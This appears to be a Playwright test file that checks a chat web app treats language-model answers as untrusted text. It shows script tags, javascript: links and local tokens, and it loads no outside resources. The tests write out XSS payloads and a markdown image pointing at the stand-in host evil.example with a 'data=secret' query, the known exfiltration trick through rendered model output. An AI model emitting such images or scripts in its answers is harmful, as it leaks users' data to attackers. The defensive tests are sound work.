// Scenarios B11 and B12: a model answer is text from a stranger.
import { readdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
import { expect, test } from "@playwright/test";
import { answer, answerWith, openChat, send } from "./helpers";

test.describe("B11 answers can't take over the page", () => {
  test("HTML is shown, not run", async ({ page }) => {
    await openChat(page);
    await send(page, "/html");
    await expect(answer(page)).toContainText("<script>window.__pwned = true</script>");
    await expect(answer(page)).toContainText("onerror");
    expect(await page.evaluate(() => "__pwned" in window)).toBe(false);
    await expect(answer(page).locator("script, img, iframe")).toHaveCount(0);
  });

  test("markdown looks like markdown", async ({ page }) => {
    await openChat(page);
    await send(page, "/markdown");
    await expect(answer(page).locator("li")).toHaveCount(2);
    await expect(answer(page).locator("strong")).toHaveText("First");
    await expect(answer(page).locator("pre code")).toContainText("nvidia-smi");
  });

  test("pictures from the internet are never loaded", async ({ page }) => {
    // The classic trick: ![x](https://evil.example/?data=your-secrets)
    const outside: string[] = [];
    page.on("request", (r) => {
      if (!r.url().startsWith("http://127.0.0.1")) outside.push(r.url());
    });
    await openChat(page);
    await answerWith(page, "Look: ![chart](https://evil.example/?data=secret) done");
    await send(page, "hello");
    await expect(answer(page)).toContainText("done");
    await expect(answer(page).locator("img")).toHaveCount(0);
    expect(outside).toEqual([]);
  });

  test("links are safe", async ({ page }) => {
    await openChat(page);
    await answerWith(page, "[good](https://example.com) and [bad](javascript:window.__pwned=1)");
    await send(page, "hello");
    const good = answer(page).getByRole("link", { name: "good" });
    await expect(good).toHaveAttribute("target", "_blank");
    await expect(good).toHaveAttribute("rel", /noopener/);
    await expect(good).toHaveAttribute("rel", /noreferrer/);
    await expect(answer(page).locator('a[href^="javascript"]')).toHaveCount(0);
  });

  test("the page follows its own security policy", async ({ page }) => {
    const violations: string[] = [];
    page.on("console", (message) => {
      if (/content security policy/i.test(message.text())) violations.push(message.text());
    });
    await openChat(page);
    await send(page, "/markdown");
    await expect(page.getByTestId("send")).toBeVisible();
    expect(violations).toEqual([]);
  });
});

test("B12 nothing secret or foreign is in the built files", () => {
  const files = (folder: string): string[] =>
    readdirSync(folder, { withFileTypes: true }).flatMap((entry) =>
      entry.isDirectory() ? files(join(folder, entry.name)) : [join(folder, entry.name)],
    );
  const built = files("dist");
  expect(built.length).toBeGreaterThan(1);
  for (const file of built) {
    const text = readFileSync(file, "utf8");
    expect(text, `${file} contains a token`).not.toMatch(/atl_[0-9a-f]{16}|mock-token/);
    expect(text, `${file} names a real server`).not.toMatch(/\.ts\.net|\b100\.\d+\.\d+\.\d+\b/);
  }
  const page = readFileSync("dist/index.html", "utf8");
  expect(page, "load nothing from other sites").not.toMatch(/(src|href)="(https?:)?\/\//);
  expect(page, "inline scripts are blocked by the policy").not.toMatch(/<script(?![^>]*\bsrc=)/);
});
